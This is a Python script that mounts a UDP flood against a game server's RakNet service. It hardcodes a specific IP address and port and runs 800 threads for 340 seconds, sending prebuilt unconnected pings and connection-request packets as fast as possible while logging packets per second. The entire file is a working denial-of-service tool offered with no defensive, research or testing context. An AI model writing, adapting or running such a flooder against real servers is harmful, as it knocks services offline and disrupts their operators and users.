import socket, os, struct, random, time, threading

TARGET   = "34.0.15.248"
PORT     = 13162
DURATION = 340
THREADS  = 800

# RakNet magic
RAKNET_MAGIC = bytes([
    0x00, 0xff, 0xff, 0x00,
    0xfe, 0xfe, 0xfe, 0xfe,
    0xfd, 0xfd, 0xfd, 0xfd,
    0x12, 0x34, 0x56, 0x78
])

def build_unconnected_ping():
    # ID_UNCONNECTED_PING = 0x01
    pkt  = b'\x01'
    pkt += struct.pack('>Q', int(time.time() * 1000) & 0xFFFFFFFFFFFFFFFF)
    pkt += RAKNET_MAGIC
    pkt += struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))
    return pkt

def build_unconnected_ping2():
    # ID_UNCONNECTED_PING_OPEN_CONNECTIONS = 0x02
    pkt  = b'\x02'
    pkt += struct.pack('>Q', int(time.time() * 1000) & 0xFFFFFFFFFFFFFFFF)
    pkt += RAKNET_MAGIC
    pkt += struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))
    return pkt

def build_open_connection_req1():
    # ID_OPEN_CONNECTION_REQUEST_1 = 0x05
    mtu_sizes = [1492, 1200, 576]
    mtu = random.choice(mtu_sizes)
    pkt  = b'\x05'
    pkt += RAKNET_MAGIC
    pkt += b'\x0b'                          # raknet protocol version
    pkt += b'\x00' * (mtu - len(pkt) - 4)  # padding to MTU
    return pkt

def build_open_connection_req2():
    # ID_OPEN_CONNECTION_REQUEST_2 = 0x07
    pkt  = b'\x07'
    pkt += RAKNET_MAGIC
    # server address
    pkt += b'\x04'                                          # IPv4
    pkt += socket.inet_aton(TARGET)
    pkt += struct.pack('>H', PORT)
    pkt += struct.pack('>H', random.choice([1492, 1200]))   # MTU
    pkt += struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))  # client GUID
    return pkt

def build_connection_request():
    # ID_CONNECTION_REQUEST = 0x09
    pkt  = b'\x09'
    pkt += struct.pack('>Q', random.randint(0, 0xFFFFFFFFFFFFFFFF))  # client GUID
    pkt += struct.pack('>Q', int(time.time() * 1000) & 0xFFFFFFFFFFFFFFFF)
    pkt += b'\x00'   # no security
    return pkt

# prebake all packet types
BUILDERS = [
    build_unconnected_ping,
    build_unconnected_ping2,
    build_open_connection_req1,
    build_open_connection_req2,
    build_connection_request,
]

PKTS = []
for _ in range(10000):
    builder = random.choice(BUILDERS)
    try:
        PKTS.append(builder())
    except:
        PKTS.append(build_unconnected_ping())

sent = 0
lock = threading.Lock()
stop = threading.Event()

def flood(tid):
    global sent
    sock = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    sock.setsockopt(socket.SOL_SOCKET, socket.SO_SNDBUF, 8 * 1024 * 1024)
    sock.setblocking(False)
    sock.connect((TARGET, PORT))

    n     = len(PKTS)
    idx   = (tid * 137) % n
    local = 0

    while not stop.is_set():
        try:
            sock.send(PKTS[idx % n])
            local += 1
            idx   += 1
        except BlockingIOError:
            pass
        except:
            pass

    with lock:
        sent += local
    sock.close()

def stats():
    start = time.time()
    prev  = 0
    while not stop.is_set():
        time.sleep(10)
        cur     = sent
        elapsed = time.time() - start
        pps     = (cur - prev) / 10
        prev    = cur
        print(f"[*] {elapsed:.0f}s | {cur:,} pkts | {pps:,.0f} pps", flush=True)

print(f"[*] RakNet flood | {TARGET}:{PORT} | {THREADS} threads | {DURATION}s", flush=True)

threading.Thread(target=stats, daemon=True).start()

threads = []
for i in range(THREADS):
    t = threading.Thread(target=flood, args=(i,), daemon=True)
    t.start()
    threads.append(t)

time.sleep(DURATION)
stop.set()

for t in threads:
    t.join(timeout=2)

print(f"[*] done — {sent:,} total", flush=True)
